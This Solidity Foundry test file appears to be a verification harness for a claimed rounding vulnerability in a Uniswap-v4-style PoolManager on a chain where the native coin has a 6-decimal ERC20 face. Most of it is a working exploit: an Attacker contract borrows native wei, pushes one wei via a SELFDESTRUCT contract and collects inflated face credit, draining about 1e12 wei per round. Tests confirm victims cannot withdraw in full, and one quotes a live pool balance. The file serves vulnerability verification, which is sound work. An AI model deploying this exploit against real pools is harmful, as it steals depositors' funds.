// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

// Verifier harness written from scratch (cycle 49, verify-monad-compiled-ledger-dataflow-1).
// Local model of Arc's native coin: one wei balance per address, exposed twice:
//   - as native address(0) in wei (18 decimals), and
//   - as an ERC20 "face" with 6 decimals whose balanceOf = floor(wei / 1e12) and whose
//     transfer(to, x) moves x * 1e12 wei of the SAME balance.
// The model uses the forge cheatcode `deal` to move the shared native balance.

import {Test, Vm} from "forge-std/Test.sol";
import {PoolManager} from "../src/PoolManager.sol";
import {IPoolManager} from "../src/interfaces/IPoolManager.sol";
import {IUnlockCallback} from "../src/interfaces/callback/IUnlockCallback.sol";
import {Currency} from "../src/types/Currency.sol";

Vm constant HEVM = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

/// Face of the native coin. SCALE = 1e12 models Arc (6-dec face over 18-dec native).
/// SCALE = 1 is the negative-control face (exact, same unit as native).
contract NativeFace {
    uint256 public immutable SCALE;
    uint8 public immutable decimals;

    constructor(uint256 scale, uint8 dec) {
        SCALE = scale;
        decimals = dec;
    }

    function balanceOf(address a) external view returns (uint256) {
        return a.balance / SCALE;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        uint256 w = amount * SCALE;
        require(msg.sender.balance >= w, "face: insufficient");
        HEVM.deal(msg.sender, msg.sender.balance - w);
        HEVM.deal(to, to.balance + w);
        return true;
    }
}

/// Pushes its whole value to `to` with SELFDESTRUCT from the constructor (works under EIP-6780).
contract Pusher {
    constructor(address to) payable {
        selfdestruct(payable(to));
    }
}

contract Depositor is IUnlockCallback {
    IPoolManager immutable pm;

    constructor(IPoolManager _pm) {
        pm = _pm;
    }

    receive() external payable {}

    function deposit() external payable {
        pm.unlock(abi.encode(uint8(0), msg.value));
    }

    function withdrawAll() external {
        uint256 bal = pm.balanceOf(address(this), 0);
        pm.unlock(abi.encode(uint8(1), bal));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (uint8 op, uint256 amt) = abi.decode(data, (uint8, uint256));
        if (op == 0) {
            pm.sync(Currency.wrap(address(0)));
            pm.settle{value: amt}();
            pm.mint(address(this), 0, amt);
        } else {
            pm.burn(address(this), 0, amt);
            pm.take(Currency.wrap(address(0)), address(this), amt);
        }
        return "";
    }
}

contract Attacker is IUnlockCallback {
    IPoolManager immutable pm;
    Currency immutable face;
    Currency constant NATIVE = Currency.wrap(address(0));
    uint256 public lastCredit;
    uint256 public gasPerRound;

    constructor(IPoolManager _pm, Currency _face) {
        pm = _pm;
        face = _face;
    }

    receive() external payable {}

    /// push = wei pushed by SELFDESTRUCT after sync(face); shortBy = how far below the
    /// face boundary we stop (0 = exactly r+1 taken, the claimed sequence).
    function attack(uint256 rounds, uint256 push, int256 adj) external {
        pm.unlock(abi.encode(rounds, push, adj));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (uint256 rounds, uint256 push, int256 adj) = abi.decode(data, (uint256, uint256, int256));
        uint256 scale = NativeFace(Currency.unwrap(face)).SCALE();
        for (uint256 i; i < rounds; ++i) {
            uint256 g0 = gasleft();
            uint256 r = address(pm).balance % scale;
            uint256 t = uint256(int256(r + 1) + adj); // native taken (borrowed) this round
            if (t > address(pm).balance) t = address(pm).balance;
            pm.take(NATIVE, address(this), t);
            pm.sync(face);
            if (push > 0) new Pusher{value: push}(address(pm));
            uint256 credit = pm.settle();
            lastCredit = credit;
            if (credit > 0) pm.take(face, address(this), credit);
            pm.sync(NATIVE);
            pm.settle{value: t}();
            gasPerRound = g0 - gasleft();
        }
        return "";
    }
}

contract ArcFaceVerify is Test {
    PoolManager pm;
    NativeFace face;
    Attacker atk;
    Depositor victim;

    function _setup(uint256 scale, uint8 dec, uint256 victimDeposit) internal {
        pm = new PoolManager(address(0xBEEF));
        face = new NativeFace(scale, dec);
        atk = new Attacker(IPoolManager(address(pm)), Currency.wrap(address(face)));
        victim = new Depositor(IPoolManager(address(pm)));
        vm.deal(address(this), 1e30);
        victim.deposit{value: victimDeposit}();
        vm.deal(address(atk), 1e18); // attacker capital, 1 native unit
    }

    function _attackerWorth() internal view returns (int256) {
        // native wei; the face is the same balance so it is not counted twice.
        // attacker holds no ERC-6909 claims (checked below).
        return int256(address(atk).balance);
    }

    // Claimed behaviour on the Arc model.
    function test_arc_round_victim_short() public {
        uint256 N0 = 2728747209619607796931303; // live Arc PM native quoted by the claim
        _setup(1e12, 6, N0);
        assertEq(address(pm).balance, N0);
        int256 w0 = _attackerWorth();
        uint256 pushed = 3; // 1 wei per round, sent out of attacker funds below
        vm.deal(address(atk), address(atk).balance); // no-op, explicit
        atk.attack(3, 1, 0);
        // push wei came from atk's own balance via new Pusher{value:1}
        int256 w1 = _attackerWorth();
        emit log_named_uint("credit last round", atk.lastCredit());
        emit log_named_uint("gas per round", atk.gasPerRound());
        emit log_named_int("attacker net wei (3 rounds, before tx gas)", w1 - w0);
        emit log_named_uint("PM native after", address(pm).balance);
        emit log_named_uint("PM loss", N0 - address(pm).balance);
        assertEq(atk.lastCredit(), 1);
        assertEq(N0 - address(pm).balance, 3 * (1e12 - 1));
        assertEq(w1 - w0, int256(3 * (1e12 - 1)));
        assertEq(pm.balanceOf(address(atk), 0), 0);
        assertEq(pm.balanceOf(address(atk), uint160(address(face))), 0);
        pushed;
        // honest claim holder can no longer withdraw in full
        vm.expectRevert();
        victim.withdrawAll();
    }

    // Small deposit, many rounds: victim is short by rounds*(1e12-1)
    function test_arc_small_victim() public {
        uint256 N0 = 5e12 + 7;
        _setup(1e12, 6, N0);
        int256 w0 = _attackerWorth();
        atk.attack(4, 1, 0);
        assertEq(address(pm).balance, N0 - 4 * (1e12 - 1));
        assertEq(_attackerWorth() - w0, int256(4 * (1e12 - 1)));
        vm.expectRevert();
        victim.withdrawAll();
    }

    // Negative control 1: no push -> credit 0, no gain, victim withdraws fully.
    function test_control_no_push() public {
        uint256 N0 = 5e12 + 7;
        _setup(1e12, 6, N0);
        int256 w0 = _attackerWorth();
        atk.attack(3, 0, 0);
        assertEq(atk.lastCredit(), 0);
        assertEq(address(pm).balance, N0);
        assertEq(_attackerWorth(), w0);
        victim.withdrawAll();
        assertEq(address(pm).balance, 0);
    }

    // Negative control 2: borrow one wei less (boundary not crossed) -> credit 0.
    function test_control_one_short() public {
        uint256 N0 = 5e12 + 7;
        _setup(1e12, 6, N0);
        int256 w0 = _attackerWorth();
        // take only r wei: balance stays at a multiple of 1e12, +1 push does not cross
        atk.attack(1, 1, -1);
        assertEq(atk.lastCredit(), 0);
        assertEq(_attackerWorth(), w0 - 1); // the pushed wei is simply donated
        assertEq(address(pm).balance, N0 + 1);
        victim.withdrawAll();
    }

    // Negative control 3: exact face (scale 1) -> credit equals push, no gain.
    function test_control_exact_face() public {
        uint256 N0 = 5e12 + 7;
        _setup(1, 18, N0);
        int256 w0 = _attackerWorth();
        atk.attack(3, 1, 0);
        assertEq(atk.lastCredit(), 1);
        assertEq(address(pm).balance, N0 + 0); // push 1 in, take(face,1) moves 1 wei out
        assertEq(_attackerWorth(), w0);
        victim.withdrawAll();
    }
}
